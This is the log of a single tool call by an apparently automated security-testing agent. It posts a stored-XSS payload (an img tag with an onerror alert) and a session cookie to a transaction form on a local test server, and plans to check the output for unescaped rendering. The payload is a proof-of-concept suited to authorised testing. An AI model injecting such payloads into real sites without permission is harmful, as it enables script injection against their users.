# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, expect 302→/transactions; 随后 GET /transactions 检查未转义输出","directly_call_identifier":"xss_img_payload_retest_cookie","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=.eJwlzrkNwzAMAMBdVKcgZfGxlzEoPnBaO66C7J4AuQnu3fY68zra9jrvfLT9GW1rHB3QVhcOUJtAUoUk6BG6MjL1ZTCMLuCT2As7FmqQZRANAZurkgYvXS2h1F1GWI3RTVTFpcB6OlcSIoA6YubUBV210qn9IveV53-D7fMFgckvCg.atYgLw.lRcDLZcYQImt-tf_0pY9yS_ADGQ","https":"auto","method":"POST","post-params":"name=\"\u003e\u003cimg src=x onerror=alert(1)\u003e\u0026email=xss2@test.com\u0026amount=2","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:5003/add_transaction"},"next_movements":[{"content":"已重登录获取新鲜 cookie，重发 img onerror payload 后检查 /transactions 是否未转义输出","id":"xss_stored_script","op":"doing"}]}
```

